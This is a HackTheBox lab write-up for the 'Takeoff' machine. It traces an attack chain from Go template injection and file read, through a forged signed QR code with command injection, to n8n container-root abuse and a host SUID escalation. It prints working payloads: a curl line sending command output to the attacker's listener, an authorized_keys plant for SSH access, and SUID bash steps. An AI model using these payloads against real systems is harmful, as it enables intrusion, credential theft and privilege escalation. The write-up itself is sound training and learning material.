---
title: "HackTheBox — Takeoff"
machine: "Takeoff"
image: /machines/takeoff.png
platform: "HackTheBox"
difficulty: "Medium"
os: "Linux (Debian 13)"
season: "Season 12"
points: 30
date: "2026-10-31"
tags: ["linux", "go", "ssti", "qr", "container", "privilege-escalation"]
summary: "A Go/Echo web app: SSTI into the ticket PDF renderer, a forged signed QR code, an internal automation service, and a container-to-host boundary crossed for root."
repo: "https://github.com/giuskywalkerxyz/htb-writeups-retired/tree/main/Takeoff"
downloads:
  - label: "Takeoff — Go forgers & n8n workflow"
    description: "Working Go QR forge/reforge tools, n8n workflow JSON and full command checklist."
    filename: "takeoff-scripts.zip"
    url: "/writeups/takeoff/takeoff-scripts.zip"
    size: 4088
    files:
      - "takeoff-scripts/README.md"
      - "takeoff-scripts/forge.go"
      - "takeoff-scripts/n8n-workflow.json"
      - "takeoff-scripts/reforge.go"
---

## Overview

```
Go/Echo ticket app → SSTI in boarding-pass notes (rendered into the PDF) →
echo Context.File() file read → leak TICKET_VALIDATION_TOKEN + N8N_API_KEY →
forge the signed check-in QR (gob + HMAC) → NotifyCmd command injection → www-data →
n8n API (Execute Command node = root in container) → /root bind-mounted from /home/kpark →
user → SSH as kpark → container-root writes SUID bash on the host → root
```

"HTB Airways" is a flight-booking app written in Go (Echo). A boarding-pass *notes*
field is rendered through `text/template` straight into the ticket PDF — and the root
template object exposes Echo's `Context.File()`, turning the SSTI into arbitrary file
read. That leaks two environment secrets, one of which signs the check-in QR code. The
QR is a gob-encoded struct protected by an HMAC, so with the key you can forge one whose
`NotifyCmd` field runs your command. From `www-data` the leaked n8n API key drives an
Execute Command node that runs as **root inside the n8n container**, whose `/root` is a
bind mount of the host's `/home/kpark` — enough for the user flag, an SSH key, and
finally a host SUID bash for root.

## 0. A network gotcha first — MTU

Every `GET` that returned a 200 **body** hung, while `HEAD` and `303` redirects came back
instantly. That split — small responses fine, large bodies black-holed — is a classic
**MTU problem on the VPN tunnel**: full-size body packets were being dropped.

```
sudo ifconfig utun6 mtu 1300     # utun6 was the HTB VPN interface; substitute yours if different
```

After clamping the tunnel MTU, the app responded normally. Worth remembering before you
conclude an app is "broken."

## 1. Recon

```
nmap -sC -sV -p- 10.129.22.252
22/tcp open  ssh   OpenSSH 10.0p2 (Debian 13)
80/tcp open  http  nginx  →  Go/Echo "HTB Airways Booking"
```

Only 22 and 80 are exposed on `10.129.22.252`. Internally (seen later) the app listens on `127.0.0.1:3000`
behind nginx, with MySQL on `:3306` and — importantly — **n8n on `127.0.0.1:5678`**.

The `405 Method Not Allowed` responses with an `Allow:` header are the Echo framework's
fingerprint.

## 2. SSTI → arbitrary file read

Register, search a flight, select a seat, add a payment card, pay, and you land on the
trip page with a **notes** field: `POST /tickets/<PNR>/notes`. Those notes are *"printed
on your downloaded ticket"* — i.e. rendered into the PDF at `GET /tickets/<PNR>/download`.

The notes are HTML-escaped in the page, but evaluated as a **Go `text/template`** when the
PDF is generated:

```
{{print "SSTI" 1337}}   → SSTI1337      (in the PDF text)
{{.}}                    → {Request:0x.. User:0x..}
{{printf "%T" .}}        → *handlers.notesCtx
```

No FuncMap / sprig is registered (so `env`, `readFile`, `upper`, … all fall back to
literal). But the **root object type matters**: `*handlers.notesCtx` embeds Echo's
`Context`, which has a `File(path)` method:

```
{{.File "/etc/hostname"}}        → takeoff.htb
{{.File "/proc/self/environ"}}   → environment of the app process
```

Long values wrap across PDF lines, so pipe the output through a builtin to keep it as one
token and reassemble it:

```
{{.File "/proc/self/environ" | urlquery}}   → URL-encode, then URL-decode locally
```

`/proc/self/environ` (the app runs as `www-data`) leaks:

- `TICKET_VALIDATION_TOKEN` — the HMAC key for the check-in QR
- `N8N_API_KEY` — a JWT for the internal n8n API

## 3. Forging the signed check-in QR → RCE

Decoding the boarding-pass QR (`pdftoppm` + `zbarimg`) yields base64 of:

```
gob( VerifyTicketAuthenticity{ Data: <JSON> } )  ‖  HMAC-SHA256(gob, TICKET_VALIDATION_TOKEN)
```

where the JSON is `{PNR, Token, Seat, Passenger, NotifyCmd}` and **`NotifyCmd`** is run via
`sh -c` during check-in. The check-in form posts this base64 as `qr_data` to
`POST /api/check-in`.

You don't need Go to rebuild the blob. The gob stream is the fixed type definition plus a
value message whose three length prefixes are simply `L`, `L+4`, `L+8` for a JSON of length
`L`. A small Python encoder reproduces the original QR **byte-for-byte**, then signs with the
leaked token:

```python
sig = hmac.new(TICKET_VALIDATION_TOKEN, gob_blob, hashlib.sha256).digest()
qr  = base64.b64encode(gob_blob + sig)
```

Keep `PNR`/`Token`/`Seat`/`Passenger` as-is (so DB validation passes) and set `NotifyCmd` to
your payload. Command injection, confirmed by timing:

```
NotifyCmd = "check-in-notify --email x; sleep 6"   → response delayed ~6s
```

The response doesn't echo command output, so exfiltrate over HTTP to a listener on the VPN IP
(`10.10.14.101` in this run):

```text
NotifyCmd = "x; { id; } 2>&1 | curl --data-binary @- http://10.10.14.101:8000/r"
→ uid=33(www-data)
```

A working Go forgery tool (`forge.go`), a variant that rewrites a real QR while preserving
`PNR`/`Token`/`Seat`/`Passenger` (`reforge.go`), and the ready `n8n-workflow.json` are in the
download bundle.

## 4. n8n → root in container → user

`www-data` isn't in the `docker` group, but the leaked **n8n API key** works against
`127.0.0.1:5678/api/v1` (`X-N8N-API-KEY`). Create a workflow with a **Webhook → Execute
Command** node, activate it, and hit the webhook. The Execute Command node runs as **root
inside the n8n container**.

Two practical notes:

- The node fails (and hides stdout) on a non-zero exit — end commands with `; true`.
- The container can't reach your VPN IP, so use `responseMode: lastNode` and read the
  node's `stdout` from the webhook response (the `www-data` box relays it to you).

The container's `/root` is a **bind mount of the host `/home/kpark`** (the n8n personal
project belongs to *Keith Park <kpark@takeoff.htb>*):

```
cat /root/user.txt            → user flag
```

Install your SSH key into kpark's home via the same node:

```
mkdir -p /root/.ssh; echo '<pubkey>' > /root/.ssh/authorized_keys
chmod 700 /root/.ssh; chmod 600 /root/.ssh/authorized_keys; chown -R 1001:1001 /root/.ssh
```

→ `ssh -i kpark_key kpark@10.129.22.252` — a real shell as **kpark**.

## 5. Privilege escalation → root

The bind mount is not user-namespaced: files the container creates as **uid 0** are owned
by **root on the host**. So:

1. As kpark, copy the host bash into the shared directory: `cp /bin/bash ~/rootbash`.
2. Via the n8n (container-root) node: `chown root:root /root/rootbash && chmod 4755 /root/rootbash`.
3. Back as kpark: `~/rootbash -p -c 'id; cat /root/root.txt'` → `euid=0 root` → **root flag**.

> The exact user/root flag strings and per-instance env secrets (`TICKET_VALIDATION_TOKEN`,
> `N8N_API_KEY`) were not archived in local notes; the bundle's `forge.go`/`reforge.go` accept them
> directly on the command line once recovered from `/proc/self/environ`.

## Lessons

- Small responses OK but large 200 bodies hanging over a VPN = suspect **tunnel MTU** before blaming the app.
- Go SSTI isn't only about FuncMaps: the **type of the root object** decides your gadgets — here Echo's `Context.File()` is a clean LFI.
- A **signed** value is still attacker input once the key leaks. HMAC proves integrity, not that the content is safe — `NotifyCmd` should never have been executable, signed or not.
- An exposed automation platform (n8n) with an Execute Command node is RCE as container root; a **bind mount** is the bridge back to the host.
- Container-root writing into a host-mounted directory = root-owned files on the host → trivial SUID.

## References

- Chain outline cross-referenced from a public writeup; all payloads were built and verified live.
- OnSecurity — *Method Confusion In Go SSTIs Lead To File Read And RCE* (the `echo.Context.File` gadget).
